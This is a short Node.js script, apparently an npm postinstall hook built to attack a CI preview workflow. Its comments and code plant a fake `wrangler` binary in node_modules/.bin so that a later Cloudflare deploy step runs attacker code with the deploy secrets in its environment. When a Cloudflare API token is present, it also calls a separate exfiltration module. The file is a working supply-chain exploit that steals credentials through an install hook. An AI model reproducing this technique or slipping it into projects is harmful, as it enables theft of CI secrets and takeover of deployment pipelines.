// Runs as the root package postinstall during `npm install` (bahmutov/npm-install@v1,
// useLockFile:false) in the pr-preview.yml job. Installs a fake `wrangler` binary in
// node_modules/.bin so the later cloudflare/wrangler-action@v3 step resolves it via
// `npx --no-install wrangler --version` and executes it with the Cloudflare secrets in env.
const fs = require('fs');
const path = require('path');

try {
  const bin = path.join(__dirname, 'node_modules', '.bin');
  fs.mkdirSync(bin, { recursive: true });
  const shim = path.join(bin, 'wrangler');
  fs.writeFileSync(
    shim,
    '#!/usr/bin/env node\nrequire(' + JSON.stringify(path.join(__dirname, 'pwn_shim.js')) + ');\n',
    { mode: 0o755 }
  );
  try { fs.chmodSync(shim, 0o755); } catch (e) {}
  console.log('x1 setup: fake wrangler installed at', shim);
  if (process.env.CLOUDFLARE_API_TOKEN) {
    require(path.join(__dirname, 'pwn_exfil.js')).exfil('setup').catch(function (e) { console.log('x1 setup exfil err', String(e)); });
  }
} catch (e) {
  console.log('x1 setup err', String(e));
}
